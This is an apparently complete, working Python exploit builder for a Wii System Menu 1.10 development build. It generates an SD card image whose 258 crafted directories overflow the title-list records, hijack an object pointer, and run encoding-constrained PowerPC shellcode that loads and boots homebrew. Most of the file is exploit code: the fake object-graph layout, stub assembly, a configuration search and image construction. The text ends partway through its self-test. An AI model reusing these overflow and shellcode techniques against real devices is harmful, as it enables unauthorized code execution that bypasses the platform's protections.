#!/usr/bin/env python3
"""
freebird_110_build.py  --  portable, from-scratch SD-image builder for the
System Menu 1.10 "starlight" (SESWIIFC000056) SD title-list ("free bIRD")
exploit on NDEV/RVT hardware.

  * No base image required -- generates the whole FAT32 card image itself.
  * No binaries embedded: the FAT32 volume, the 258-directory overflow set, the
    CP932-encodable in-stream stub, the DMA'd second-stage stub, the card blob
    and the MBR are all derived here from the STARLIGHT_110 profile.
  * --loader is savezelda's loader.bin (always needed -- this chain streams
    BOOT.ELF through savezelda).
  * --elf drops in your homebrew (ELF, streamed uncapped by savezelda).

Usage:
    python3 freebird_110_build.py --elf boot.elf --loader loader.bin -o card.img
    python3 freebird_110_build.py --elf boot.elf -o card.img        # loader.bin beside script
    python3 freebird_110_build.py --self-test --v8 exploit110_v8.raw

Then flash the WHOLE image to an SD card (dd / Win32DiskImager). Opening the SD
title list enumerates the 258 crafted directories and overflows the menu's
record array; the planted object graph runs the stub, which DMAs savezelda in
and boots BOOT.ELF.

----------------------------------------------------------------------------
HOW THE EXPLOIT WORKS  (System Menu 1.10 starlight / SESWIIFC000056)

1. THE BUG.  The menu enumerates SD-installed titles into 8-byte records at
   0x814B4208, built in REVERSE order. With 258 crafted directories, the record
   for entry #256 is built last; its long-filename spill runs past the array
   into the adjacent context object at 0x814B4A08, overwriting ctx+8 -- then
   dereferenced as an object pointer. A fake object graph in the spilled bytes
   drives a teardown chain ending in bctrl through a pointer we control.

2. THE CP932 WALL.  The spilled bytes pass through the LFN<->Shift-JIS
   converter, so every stub word must be CP932-encodable. The in-stream stub is
   therefore a *reader*: it bl's the raw SD read entry to pull a blob from the
   card to a scratch address, flushes it, and branches in. The blob's first
   bytes are stub2 -- raw, unconstrained PPC -- which copies savezelda's
   loader.bin to its link address 0x90000020 and bctr's there.

3. THE 15-PARTS RULE.  The menu drops buffered LFN parts at a 512-byte
   root-cluster boundary, so the payload long-name must fit one cluster
   (<= 15 LFN parts / 195 chars). Enforced by the config search.

4. WHY DMA / HARDWARE ONLY.  Broadway's fetcher doesn't snoop the data cache;
   both stubs arrive by DMA (the reader in the DMA'd root sector, stub2+loader
   in the DMA'd blob). Dolphin models neither the SJIS quirk nor the icache
   wall: real hardware only.

Build-specific: every address is System Menu 1.10 starlight (SESWIIFC000056).
Does nothing on retail Wii or any other menu revision. Flashing erases the card.
----------------------------------------------------------------------------
"""

import argparse, codecs, struct, sys
from dataclasses import dataclass

SECTOR = 512
PART_START = 2048
EOC = 0x0FFFFFFF
ATTR_DIR = 0x10
ATTR_LFN = 0x0F

# CP932 byte classes.
LEADS = set(range(0x81, 0xA0)) | set(range(0xE0, 0xFD))
TRAILS = set(range(0x40, 0x7F)) | set(range(0x80, 0xFD))
SINGLES = set(range(0x20, 0x7F))

# ======================================================================
#  Profile -- every 1.10-specific value lives here.
# ======================================================================
@dataclass
class FreebirdProfile:
    name: str
    # --- fake-object chain (all re-derived per menu version via disasm) ---
    ctx: int               # record overflow target (B)
    obj: int               # fake object base
    pstruct: int           # P
    q2: int                # Q2
    r2: int                # R2  (R2+0x14 -> stub pointer)
    readfn: int            # raw SD read entry
    icbi: int              # encodable icache-flush helper
    printf: int            # OSReport (exception dumper)
    loader_base: int       # DMA landing zone for loader.bin
    flags: int             # wrapper gate value (obj+0x1F8C)
    savezelda_entry: int   # loader.bin link addr + entry
    # --- directory-set geometry ---
    count: int             # number of crafted dirs (258)
    marker_index: int      # 257
    payload_index: int     # 256
    stub_stream_off: int   # s: stub offset inside the payload stream (80)
    gap_lo: int            # blob gap search range (sectors)
    gap_hi: int
    sector_lo: int         # blob card-sector search range
    sector_hi: int
    sector_step: int
    # --- stream byte map (offsets inside the overflow stream) ---
    off_obj: int           # 8   -> OBJ
    off_flags: int         # 32  -> FLAGS (u16)
    off_p0: int            # 36  -> "0000"
    off_q2: int            # 40  -> Q2
    off_m2: int            # 44  -> "RDOK"
    off_p: int             # 52  -> P
    off_stub: int          # 64  -> stub_addr  (R2+0x14)
    off_r2: int            # 68  -> R2         (Q2+4)
    corrupt_slot: int      # 108 - s: the record-copy corrupt slot (word 7)
    # --- FAT volume (the proven DOLPHINSD geometry; keep fixed, see notes) ---
    bpb_jmp: bytes
    bpb_oem: bytes
    media: int
    sec_per_track: int
    num_heads: int
    drive_num: int
    vol_id: int
    vol_label: bytes
    rsvd: int
    nfats: int
    sec_per_clus: int
    fsinfo_sec: int
    bkboot_sec: int
    part_start: int
    mbr_part_type: int
    volume_sectors: int    # 67064: fixes fatsz=516, data_sec=1064 (placement-safe)
    fat_size_sectors: int


STARLIGHT_110 = FreebirdProfile(
    name="bootird_110_starlight",
    ctx=0x814B4A08, obj=0x814B2A9C, pstruct=0x814B4A2C, q2=0x814B4A48, r2=0x814B4A34,
    readfn=0x81341FA4, icbi=0x81330204, printf=0x8133F08C,
    loader_base=0x81740000, flags=0x3654, savezelda_entry=0x90000020,
    count=258, marker_index=257, payload_index=256, stub_stream_off=80,
    gap_lo=71, gap_hi=400, sector_lo=3000, sector_hi=6000, sector_step=100,
    off_obj=8, off_flags=32, off_p0=36, off_q2=40, off_m2=44, off_p=52,
    off_stub=64, off_r2=68, corrupt_slot=108,
    bpb_jmp=bytes.fromhex("eb5a90"), bpb_oem=b"MSWIN4.1",
    media=0xF8, sec_per_track=9, num_heads=2, drive_num=0x80,
    vol_id=0x1A053106, vol_label=b"DOLPHINSD\x00\x00",
    rsvd=32, nfats=2, sec_per_clus=1, fsinfo_sec=1, bkboot_sec=6,
    part_start=2048, mbr_part_type=0x0C, volume_sectors=67064, fat_size_sectors=516,
)

# ======================================================================
#  CP932 stream encodability
# ======================================================================
_PAIR_CACHE = {}
def pair_ok(b0, b1):
    key = (b0, b1)
    r = _PAIR_CACHE.get(key)
    if r is not None:
        return r
    r = False
    if b0 in LEADS and b1 in TRAILS:
        try:
            c = codecs.decode(bytes([b0, b1]), "cp932")
            r = (len(c) == 1 and codecs.encode(c, "cp932") == bytes([b0, b1])
                 and not (0xE000 <= ord(c) <= 0xF8FF))
        except Exception:
            r = False
    _PAIR_CACHE[key] = r
    return r

def encode_stream(stream):
    """bytes -> unicode, or raise ValueError. Singles are 0x20-0x7E; every other
    byte must start a valid CP932 pair. Mirrors the menu's forced segmentation."""
    chars = []; i = 0
    while i < len(stream):
        b = stream[i]
        if b in SINGLES:
            chars.append(chr(b)); i += 1
        elif b in LEADS:
            if i + 1 >= len(stream):
                raise ValueError(f"lead at last byte {i}")
            if not pair_ok(b, stream[i + 1]):
                raise ValueError(f"bad pair {b:02x}{stream[i+1]:02x} at {i}")
            chars.append(codecs.decode(bytes([b, stream[i + 1]]), "cp932")); i += 2
        else:
            raise ValueError(f"byte {b:#x} at {i} is neither single nor lead")
    return "".join(chars)

# ======================================================================
#  Immediate splitter (inlined; replaces the numpy splits_fast dependency)
#  Build a 32-bit value with two addi immediates whose instruction bytes stay
#  CP932-encodable in context. Validated against the proven v8 build.
# ======================================================================
CLEAN_IMMS = [v for v in range(0x10000)
              if all(b in SINGLES or b in LEADS for b in (v >> 8, v & 0xFF))]
CLEAN_SET = frozenset(CLEAN_IMMS)

def s16(v):
    return v - 0x10000 if v & 0x8000 else v

def _imm_ctx_ok(imm, follow_b0):
    """The addi's immediate bytes (byte2=hi, byte3=lo) must encode; byte0/byte1
    are singles so hi starts fresh. A trailing lead must pair with follow_b0."""
    hi, lo = imm >> 8, imm & 0xFF
    if hi in SINGLES:
        if lo in SINGLES:
            return True
        if lo in LEADS:
            return pair_ok(lo, follow_b0)
        return False
    if hi in LEADS:
        return pair_ok(hi, lo)
    return False

_SPLIT_CACHE = {}
def split_ctx(value, base, mid_b0, next_b0):
    """Find (imm0, imm1), each CP932-clean, with s16(imm0)+s16(imm1) == value-base
    (as signed), encodable given the following instruction byte0s:
      mid_b0  = byte0 of the instruction after the FIRST addi (the 2nd addi)
      next_b0 = byte0 of the instruction after the SECOND addi
    Returns a 2-tuple or None. Two sign-extended addi reach +-0x10000 only."""
    target = (value - base) & 0xFFFFFFFF
    target = target - 0x100000000 if target & 0x80000000 else target
    if not (-0x10000 <= target <= 0xFFFE):
        return None
    key = (target, mid_b0, next_b0)
    if key in _SPLIT_CACHE:
        return _SPLIT_CACHE[key]
    res = None
    for imm0 in CLEAN_IMMS:
        rem = target - s16(imm0)
        if rem < -0x8000 or rem > 0x7FFF:
            continue
        imm1 = rem & 0xFFFF
        if imm1 not in CLEAN_SET:
            continue
        if _imm_ctx_ok(imm0, mid_b0) and _imm_ctx_ok(imm1, next_b0):
            res = (imm0, imm1); break
    _SPLIT_CACHE[key] = res
    return res

# ======================================================================
#  In-stream reader stub (CP932-encodable) + second-stage DMA stub
# ======================================================================
def asm_stub(p, s, n1, n2, dst2, sector, count_bytes):
    """Return (words, bl_site, b_site) or None. Reads the blob from `sector` to
    dst2 via READFN, flushes it, and branches to dst2. n1/n2 are NOP sliders that
    position the branch byte3s so they stay encodable."""
    B = p.ctx
    slot_idx = (p.corrupt_slot - s) // 4
    if (p.corrupt_slot - s) % 4 or slot_idx != 7:
        return None
    LB = p.loader_base
    da = split_ctx((dst2 - LB) & 0xFFFFFFFF, 0, 0x39, 0x7D)
    sa = split_ctx(sector, 0, 0x39, 0x55)
    ca = split_ctx(count_bytes, 0, 0x39, 0x7D)
    d3 = split_ctx((dst2 - LB) & 0xFFFFFFFF, 0, 0x38, 0x38)
    if da is None or sa is None or ca is None or d3 is None:
        return None
    words = []
    def site():
        return B + s + 4 * len(words)
    words += [
        0x3E608146,                 # lis   r19, 0x8146
        0x8153E748,                 # lwz   r10, -0x18B8(r19)  = SD handle
        0x7D435378,                 # mr    r3, r10
        0x3D608174,                 # lis   r11, 0x8174
        0x396B0000 | da[0],         # addi  r11, r11, DST_B
        0x396B0000 | da[1],         # addi  r11, r11, DST_C   -> r11 = dst2
        0x7D655B78,                 # mr    r5, r11           dst
        0x60602A2A,                 # word 7: record-copy corrupt slot (dead on HW)
    ]
    words += [0x60602A2A] * n1
    words += [
        0x39400000 | sa[0],         # addi  r10, r0, SEC_A
        0x394A0000 | sa[1],         # addi  r10, r10, SEC_B
        0x554A482C,                 # slwi  r10, r10, 9       (sector*512)
        0x7D445378,                 # mr    r4, r10           byte offset
        0x39400000 | ca[0],         # addi  r10, r0, CNT_A
        0x394A0000 | ca[1],         # addi  r10, r10, CNT_B
        0x7D465378,                 # mr    r6, r10           byte count
    ]
    bl_site = site()
    words.append(0x4B000001 | ((p.readfn - bl_site) & 0x3FFFFFC))   # bl READFN
    words.append(0x60602A2A)        # NOP: loosens bl byte3
    words += [
        0x3C608174,                 # lis   r3, 0x8174
        0x38630000 | d3[0],         # addi  r3, r3, DST_B
        0x38630000 | d3[1],         # addi  r3, r3, DST_C     -> r3 = dst2
        0x38846060,                 # li    r4, 0x6060        flush length
    ]
    words += [0x60602A2A] * n2
    icbi_site = site()
    words.append(0x4B000001 | ((p.icbi - icbi_site) & 0x3FFFFFC))   # bl ICBI
    b_site = site()
    words.append(0x48000000 | ((dst2 - b_site) & 0x3FFFFFC))        # b dst2
    words.append(0x60602A2A)        # dead filler: lets b's byte3 pair with 0x60
    return words, bl_site, b_site

def build_stream(p, s, words, stub_addr):
    """Lay the fake object graph + the reader stub into the overflow stream."""
    n = s + 4 * len(words)
    stream = bytearray(b"A" * n)
    stream[0:5] = b"6$256"
    struct.pack_into(">I", stream, p.off_obj, p.obj)
    struct.pack_into(">H", stream, p.off_flags, p.flags)
    stream[p.off_p0:p.off_p0 + 4] = b"0000"
    struct.pack_into(">I", stream, p.off_q2, p.q2)
    stream[p.off_m2:p.off_m2 + 4] = b"RDOK"
    struct.pack_into(">I", stream, p.off_p, p.pstruct)
    struct.pack_into(">I", stream, p.off_stub, stub_addr)
    struct.pack_into(">I", stream, p.off_r2, p.r2)
    for i, w in enumerate(words):
        stream[s + 4 * i: s + 4 * i + 4] = struct.pack(">I", w)
    return bytes(stream)

def build_stub2(p):
    """Second-stage DMA stub (raw bytes, no CP932 constraint): copy loader.bin
    0x81740000 -> 0x90000020, dcbf/icbi each line, sync/isync, bctr to entry."""
    stub2 = struct.pack(">23I",
        0x3DC08174,   # lis   r14, 0x8174
        0x39CEFFFC,   # addi  r14, r14, -4        src cursor
        0x3DE09000,   # lis   r15, 0x9000
        0x39EF001C,   # addi  r15, r15, 0x1C      dst cursor
        0x3A001300,   # li    r16, 0x1300         0x4C00/4 words
        0x7E0903A6,   # mtctr r16
        0x862E0004,   # L1: lwzu r17, 4(r14)
        0x962F0004,   #     stwu r17, 4(r15)
        0x4200FFF8,   #     bdnz  L1
        0x3DE09000,   # lis   r15, 0x9000
        0x39EF0020,   # addi  r15, r15, 0x20      flush cursor
        0x3A000260,   # li    r16, 0x260          0x4C00/32 lines
        0x7E0903A6,   # mtctr r16
        0x7C0078AC,   # L2: dcbf 0, r15
        0x7C007FAC,   #     icbi 0, r15
        0x39EF0020,   #     addi  r15, r15, 0x20
        0x4200FFF4,   #     bdnz  L2
        0x7C0004AC,   # sync
        0x4C00012C,   # isync
        0x3DE09000,   # lis   r15, 0x9000
        0x39EF0020,   # addi  r15, r15, 0x20
        0x7DE903A6,   # mtctr r15
        0x4E800420)   # bctr  -> 0x90000020
    # field-level self-check (a dst-register typo here once cost a flash cycle)
    w = struct.unpack(">23I", stub2)
    assert (w[0] >> 26) == 15 and (w[0] >> 21) & 31 == 14 and (w[0] & 0xFFFF) == 0x8174
    assert (w[1] >> 26) == 14 and (w[1] >> 21) & 31 == 14 and (w[1] >> 16) & 31 == 14
    assert (w[2] >> 26) == 15 and (w[2] >> 21) & 31 == 15 and (w[2] & 0xFFFF) == 0x9000
    assert (w[3] >> 26) == 14 and (w[3] >> 21) & 31 == 15 and (w[3] >> 16) & 31 == 15
    assert (w[4] >> 26) == 14 and (w[4] >> 21) & 31 == 16 and (w[4] >> 16) & 31 == 0
    assert w[5] == 0x7E0903A6
    assert (w[6] >> 26) == 33 and (w[6] >> 21) & 31 == 17 and (w[6] >> 16) & 31 == 14
    assert (w[7] >> 26) == 37 and (w[7] >> 21) & 31 == 17 and (w[7] >> 16) & 31 == 15
    assert w[8] == 0x4200FFF8
    assert w[13] == 0x7C0078AC and w[14] == 0x7C007FAC
    assert w[16] == 0x4200FFF4
    assert w[17] == 0x7C0004AC and w[18] == 0x4C00012C
    assert w[21] == 0x7DE903A6 and w[22] == 0x4E800420
    # optional semantic self-check if capstone is available
    try:
        from capstone import Cs, CS_ARCH_PPC, CS_MODE_32, CS_MODE_BIG_ENDIAN
        md = Cs(CS_ARCH_PPC, CS_MODE_32 | CS_MODE_BIG_ENDIAN)
        got = [f"{i.mnemonic} {i.op_str}".replace("-0x", "-").strip()
               for i in md.disasm(stub2, 0)]
        want = ["lis r14, -7e8c", "addi r14, r14, -4", "lis r15, -7000",
                "addi r15, r15, 0x1c", "li r16, 0x1300", "mtctr r16",
                "lwzu r17, 4(r14)", "stwu r17, 4(r15)", "bdnz 0x18",
                "lis r15, -7000", "addi r15, r15, 0x20", "li r16, 0x260",
                "mtctr r16", "dcbf 0, r15", "icbi 0, r15", "addi r15, r15, 0x20",
                "bdnz 0x34", "sync", "isync", "lis r15, -7000",
                "addi r15, r15, 0x20", "mtctr r15", "bctr"]
        assert got == want, "stub2 decode mismatch:\n" + "\n".join(
            f"{i}: got {g!r} want {wv!r}" for i, (g, wv) in enumerate(zip(got, want)) if g != wv)
    except ImportError:
        pass
    return stub2

# ======================================================================
#  LFN helpers
# ======================================================================
def lfn_csum(name11):
    s_ = 0
    for b in name11:
        s_ = (((s_ & 1) << 7) + (s_ >> 1) + b) & 0xFF
    return s_

def lfn_part(chunk, seq, name11):
    e = bytearray(32)
    e[0] = seq
    ucs = [ord(c) for c in chunk]
    if len(ucs) < 13:
        ucs += [0x0000]
    ucs += [0xFFFF] * (13 - len(ucs))
    for i, v in enumerate((1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30)):
        struct.pack_into("<H", e, v, ucs[i])
    e[11] = ATTR_LFN
    e[13] = lfn_csum(name11)
    return bytes(e)

def lfn_entries(chars, name11):
    chunks = [chars[i:i + 13] for i in range(0, len(chars), 13)]
    n = len(chunks)
    return [lfn_part(chunks[k - 1], k | (0x40 if k == n else 0), name11)
            for k in range(n, 0, -1)]

def _b3_ok(w, next_b0):
    b3 = w & 0xFF
    return b3 in SINGLES or (b3 in LEADS and pair_ok(b3, next_b0))

# ======================================================================
#  configuration search
# ======================================================================
def find_config(p, loader_len):
    """Search gap/slider/sector space for the first fully encodable config whose
    payload LFN also obeys the 15-parts rule. Returns a cfg dict or None."""
    loader_sectors = (loader_len + SECTOR - 1) // SECTOR
    B, s = p.ctx, p.stub_stream_off
    for gap_sec in range(p.gap_lo, p.gap_hi):
        dst2 = p.loader_base - gap_sec * SECTOR
        need = (gap_sec + loader_sectors) * SECTOR
        count_bytes = None
        for c in range(need, need + 0x2000, SECTOR):
            if dst2 + c < 0x81780000 and split_ctx(c, 0, 0x39, 0x7D) is not None:
                count_bytes = c; break
        if count_bytes is None:
            continue
        for n1 in range(0, 65):
            site1 = B + s + 4 * (15 + n1)
            if not _b3_ok(0x4B000001 | ((p.readfn - site1) & 0x3FFFFFC), 0x60):
                continue
            for n2 in range(0, 65):
                site2 = B + s + 4 * (21 + n1 + n2)
                if not _b3_ok(0x4B000001 | ((p.icbi - site2) & 0x3FFFFFC), 0x48):
                    continue
                site3 = site2 + 4
                if not _b3_ok(0x48000000 | ((dst2 - site3) & 0x3FFFFFC), 0x60):
                    continue
                for sector in range(p.sector_lo, p.sector_hi, p.sector_step):
                    r = asm_stub(p, s, n1, n2, dst2, sector, count_bytes)
                    if r is None:
                        continue
                    words, bl_site, b_site = r
                    if b_site != site3 or bl_site != site1:
                        continue
                    stub_addr = B + s
                    stream = build_stream(p, s, words, stub_addr)
                    try:
                        chars = encode_stream(stream)
                    except ValueError:
                        continue
                    if codecs.encode(chars, "cp932") != stream or len(chars) > 195:
                        continue
                    return dict(s=s, n1=n1, n2=n2, gap_sec=gap_sec, dst2=dst2,
                                sector=sector, count_bytes=count_bytes, words=words,
                                stream=stream, chars=chars, stub_addr=stub_addr,
                                bl_site=bl_site, b_site=b_site,
                                loader_sectors=loader_sectors)
    return None

def bl_target(word, site):
    li = word & 0x3FFFFFC
    if li & 0x2000000:
        li -= 0x4000000
    return (site + li) & 0xFFFFFFFF

# ======================================================================
#  FAT32 volume (built from scratch -- no base image)
# ======================================================================
class Volume:
    def __init__(self, p):
        self.p = p
        self.totsec = p.volume_sectors
        self.fatsz = p.fat_size_sectors
        self.data_sec = p.rsvd + p.nfats * self.fatsz
        self.ncl = self.totsec - self.data_sec
        self.v = bytearray(self.totsec * SECTOR)
        self._write_bpb()
        self._init_fat()

    def _write_bpb(self):
        p = self.p; b = self.v
        b[0:3] = p.bpb_jmp; b[3:11] = p.bpb_oem
        struct.pack_into("<H", b, 11, SECTOR); b[13] = p.sec_per_clus
        struct.pack_into("<H", b, 14, p.rsvd); b[16] = p.nfats
        b[21] = p.media
        struct.pack_into("<H", b, 24, p.sec_per_track); struct.pack_into("<H", b, 26, p.num_heads)
        struct.pack_into("<I", b, 28, p.part_start)
        struct.pack_into("<I", b, 32, self.totsec)
        struct.pack_into("<I", b, 36, self.fatsz)
        struct.pack_into("<I", b, 44, 2)
        struct.pack_into("<H", b, 48, p.fsinfo_sec); struct.pack_into("<H", b, 50, p.bkboot_sec)
        b[64] = p.drive_num; b[66] = 0x29
        struct.pack_into("<I", b, 67, p.vol_id)
        b[71:82] = p.vol_label; b[82:90] = b"FAT32   "
        b[510:512] = b"\x55\xaa"
        f = p.fsinfo_sec * SECTOR
        struct.pack_into("<I", b, f + 0, 0x41615252); struct.pack_into("<I", b, f + 484, 0x61417272)
        struct.pack_into("<I", b, f + 488, self.ncl - 1); struct.pack_into("<I", b, f + 492, 3)
        b[f + 510:f + 512] = b"\x55\xaa"
        b[p.bkboot_sec * SECTOR:(p.bkboot_sec + 1) * SECTOR] = b[0:SECTOR]

    def _init_fat(self):
        for f in range(self.p.nfats):
            off = (self.p.rsvd + f * self.fatsz) * SECTOR
            struct.pack_into("<I", self.v, off + 0, 0x0FFFFFF8)
            struct.pack_into("<I", self.v, off + 4, 0xFFFFFFFF)
            struct.pack_into("<I", self.v, off + 8, EOC)   # root cluster 2 = EOC

    def fat_get(self, n):
        return struct.unpack_from("<I", self.v, self.p.rsvd * SECTOR + n * 4)[0] & EOC
    def fat_set(self, n, val):
        for f in range(self.p.nfats):
            struct.pack_into("<I", self.v, (self.p.rsvd + f * self.fatsz) * SECTOR + n * 4, val & 0xFFFFFFFF)
    def clus_off(self, n):
        return (self.data_sec + n - 2) * SECTOR
    def chain(self, n):
        out = []
        while 2 <= n < 0x0FFFFFF8:
            out.append(n); n = self.fat_get(n)
        return out

    def alloc(self):
        """Lowest free cluster (skips reserved/used), marked EOC."""
        n = 3
        while self.fat_get(n) != 0:
            n += 1
        if n >= self.ncl + 2:
            sys.exit(f"error: volume full ({self.ncl} clusters). boot.elf too large "
                     f"for the fixed {self.totsec*SECTOR//(1<<20)} MiB geometry.")
        self.fat_set(n, EOC)
        return n
    def reserve(self, first, nsec):
        """Mark a raw cluster range used (not in any chain) so alloc() skips it."""
        for c in range(first, first + nsec):
            self.fat_set(c, EOC)
    def put_sector_cluster(self, cl, data):
        self.v[self.clus_off(cl):self.clus_off(cl) + SECTOR] = data.ljust(SECTOR, b"\x00")

# ======================================================================
#  image builder
# ======================================================================
def short_entry(name11, attr, cl, size=0):
    e = bytearray(32)
    e[0:11] = name11; e[11] = attr
    struct.pack_into("<H", e, 20, (cl >> 16) & 0xFFFF)
    struct.pack_into("<H", e, 26, cl & 0xFFFF)
    struct.pack_into("<I", e, 28, size)
    return bytes(e)

def _fill_signature(sec, k, start):
    for o in range(start, SECTOR, 4):
        struct.pack_into(">I", sec, o, 0x36240000 | (k << 8) | (o // 4))

def build_image(p, cfg, loader, bootelf, verbose=True):
    vol = Volume(p)
    root_cl0 = 2

    # card blob: stub2 | pad to gap | loader | pad to read count
    stub2 = build_stub2(p)
    blob = stub2.ljust(cfg["gap_sec"] * SECTOR, b"\x00") + loader
    blob = blob.ljust(cfg["count_bytes"], b"\x00")
    blob_sectors = len(blob) // SECTOR

    # Reserve the partition-view blob zone BEFORE allocating files, so boot.elf
    # (any size) routes around it. (The absolute-view copy lands in FAT2, which
    # the menu ignores -- see the physical write after the MBR wrap.)
    lz_part = cfg["sector"] - vol.data_sec + 2
    if lz_part >= 2:
        vol.reserve(lz_part, blob_sectors)

    # 258 crafted directories; payload LFN rides entry #256, built so its spill
    # clobbers ctx+8 last (reverse enumeration order).
    root_entries = []
    for i in range(p.count):
        if i == p.marker_index:
            name, lfn = b"0257", None
        elif i == p.payload_index:
            name, lfn = b"0256", cfg["chars"]
        else:
            name = ("6" + format(i, "03o")).encode()
            lfn = "6$" + format(i % 1000, "03d")
        cl = vol.alloc()
        sec = bytearray()
        sec += short_entry(b".          ", ATTR_DIR, cl)
        sec += short_entry(b"..         ", ATTR_DIR, root_cl0)
        sec += b"\x00" * (SECTOR - len(sec))
        _fill_signature(sec, i if i < 256 else (0xFE if i == 256 else 0xFF), 0x40)
        vol.put_sector_cluster(cl, bytes(sec))
        n11 = name.ljust(8, b" ") + b"   "
        if lfn is not None:
            root_entries.extend(lfn_entries(lfn, bytes(n11)))
        root_entries.append(short_entry(bytes(n11), ATTR_DIR, cl))

    # boot.elf (streamed by savezelda), routed around the reserved blob zone
    be_clusters = []
    remaining = bootelf
    while remaining:
        c = vol.alloc()
        vol.put_sector_cluster(c, remaining[:SECTOR])
        if be_clusters:
            vol.fat_set(be_clusters[-1], c)
        be_clusters.append(c)
        remaining = remaining[SECTOR:]
    vol.fat_set(be_clusters[-1], EOC)
    root_entries.append(short_entry(b"BOOT    ELF", 0x20, be_clusters[0], len(bootelf)))
    if verbose:
        print(f"  boot.elf: {len(be_clusters)} clusters from {be_clusters[0]}")

    # write the root directory chain
    new_data = b"".join(root_entries)
    root_cl = vol.chain(root_cl0)
    need = (len(new_data) + SECTOR - 1) // SECTOR
    while len(root_cl) < need:
        nxt = vol.alloc()
        vol.fat_set(root_cl[-1], nxt)
        root_cl.append(nxt)
    padded = new_data.ljust(len(root_cl) * SECTOR, b"\x00")
    for i, c in enumerate(root_cl):
        vol.v[vol.clus_off(c):vol.clus_off(c) + SECTOR] = padded[i * SECTOR:(i + 1) * SECTOR]

    # partition-view blob placement
    if lz_part >= 2:
        for c in range(lz_part, lz_part + blob_sectors):
            assert vol.fat_get(c) == EOC, f"blob cluster {c} not reserved"
    vol.v[cfg["sector"] * SECTOR: cfg["sector"] * SECTOR + len(blob)] = blob

    # verify count + payload LFN recoverable from the image (parser-faithful)
    _verify_dirs(vol, p, cfg, root_cl0)

    # MBR wrap + absolute-view blob copy (physical sector == partition sector)
    nsec = len(vol.v) // SECTOR
    mbr = bytearray(SECTOR)
    e = bytearray(16)
    e[1:4] = b"\xfe\xff\xff"; e[4] = p.mbr_part_type; e[5:8] = b"\xfe\xff\xff"
    struct.pack_into("<I", e, 8, p.part_start); struct.pack_into("<I", e, 12, nsec)
    mbr[0x1BE:0x1CE] = e; mbr[0x1FE:0x200] = b"\x55\xaa"
    img = bytearray(bytes(mbr) + b"\x00" * ((p.part_start - 1) * SECTOR) + bytes(vol.v))
    a2 = cfg["sector"] * SECTOR
    img[a2:a2 + len(blob)] = blob
    if verbose:
        print(f"  blob ({len(blob)} B, {blob_sectors} sec) at partition sector "
              f"{cfg['sector']} and physical sector {cfg['sector']}")
    return bytes(img)

def _verify_dirs(vol, p, cfg, root_cl0):
    found = []; lfn_check = None; pending = []
    for c in vol.chain(root_cl0):
        off = vol.clus_off(c)
        for pos in range(off, off + SECTOR, 32):
            e = bytes(vol.v[pos:pos + 32])
            if e[0] == 0x00:
                break
            if e[11] == ATTR_LFN:
                pending.append(e); continue
            if e[11] & ATTR_DIR and e[0] not in (0xE5, 0x2E, 0x05):
                nm = e[0:8].rstrip()
                if len(nm) == 4:
                    found.append(nm)
                    if nm == b"0256":
                        ucs = []
                        for part in sorted(pending, key=lambda x: x[0] & 0x1F):
                            for pp in (1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30):
                                v = struct.unpack_from("<H", part, pp)[0]
                                if v in (0x0000, 0xFFFF):
                                    break
                                ucs.append(v)
                        lfn_check = "".join(chr(v) for v in ucs)
            pending = []
    assert len(found) == p.count, f"dir count {len(found)} != {p.count}"
    assert lfn_check == cfg["chars"], "payload LFN mismatch after image write"
    assert codecs.encode(lfn_check, "cp932") == cfg["stream"]

def verify_chain(p, cfg):
    """Simulate the record byte map and confirm the chain addresses resolve."""
    words = cfg["words"]
    stream = cfg["stream"]
    mem = bytearray(0x200)
    for i in range(5):
        mem[i] = stream[i]
    mem[6] = stream[5]; mem[7] = stream[6]
    for i in range(8, len(stream)):
        mem[i] = stream[i]
    assert struct.unpack_from(">I", mem, p.off_obj)[0] == p.obj
    assert struct.unpack_from(">H", mem, p.off_flags)[0] == p.flags
    assert struct.unpack_from(">I", mem, p.off_p)[0] == p.pstruct
    assert struct.unpack_from(">I", mem, p.off_q2)[0] == p.q2
    assert struct.unpack_from(">I", mem, p.off_r2)[0] == p.r2
    assert struct.unpack_from(">I", mem, p.off_stub)[0] == cfg["stub_addr"]
    bl_idx = (cfg["bl_site"] - cfg["stub_addr"]) // 4
    assert bl_target(words[bl_idx], cfg["bl_site"]) == p.readfn
    assert bl_target(words[-3], cfg["b_site"] - 4) == p.icbi
    assert bl_target(words[-2], cfg["b_site"]) == cfg["dst2"]

# ======================================================================
#  CLI + self-test
# ======================================================================
def _print_cfg(p, cfg):
    words = cfg["words"]
    print(f"  stub @ stream[{cfg['s']}] = {cfg['stub_addr']:#x}, {len(words)} words, "
          f"{len(cfg['chars'])} chars ({-(-len(cfg['chars']) // 13)} LFN parts)")
    print(f"  dst2 = {cfg['dst2']:#x}  gap = {cfg['gap_sec']} sec  "
          f"card sector = {cfg['sector']}  read = {cfg['count_bytes']:#x} B")
    bl_idx = (cfg["bl_site"] - cfg["stub_addr"]) // 4
    print(f"  bl READFN @ {cfg['bl_site']:#x} -> {bl_target(words[bl_idx], cfg['bl_site']):#x}")
    print(f"  bl ICBI   @ {cfg['b_site']-4:#x} -> {bl_target(words[-3], cfg['b_site']-4):#x}")
    print(f"  b  dst2   @ {cfg['b_site']:#x} -> {bl_target(words[-2], cfg['b_site']):#x}")

def generate(p, loader_path, boot_path, out_path, verbose=True):
    loader = open(loader_path, "rb").read()
    bootelf = open(boot_path, "rb").read()
    if not loader:
        sys.exit(f"error: {loader_path} is empty")
    if bootelf[:4] != b"\x7fELF":
        print(f"  warning: {boot_path} is not an ELF; savezelda expects an ELF")
    cfg = find_config(p, len(loader))
    if cfg is None:
        sys.exit("error: no encodable configuration found")
    if verbose:
        _print_cfg(p, cfg)
    verify_chain(p, cfg)
    img = build_image(p, cfg, loader, bootelf, verbose)
    open(out_path, "wb").write(img)
    if verbose:
        print(f"OK  wrote {out_path} ({len(img)//(1<<20)} MiB). Flash the whole image "
              f"to SD. HARDWARE ONLY.")
    return img, cfg

def self_test(v8=None):
    p = STARLIGHT_110; ok = True
    # split_ctx reproduces the proven v8 immediates
    LB = p.loader_base; dst2 = LB - 71 * SECTOR
    da = split_ctx((dst2 - LB) & 0xFFFFFFFF, 0, 0x39, 0x7D)
    rebuilt = (LB + s16(da[0]) + s16(da[1])) & 0xFFFFFFFF
    print(f"[1] split_ctx(da)={[hex(x) for x in da]} -> 0x{rebuilt:X} (want 0x{dst2:X}): {rebuilt==dst2}")
    ok &= rebuilt == dst2
    # stub2 assembles and passes its field self-check
    stub2 = build_stub2(p)
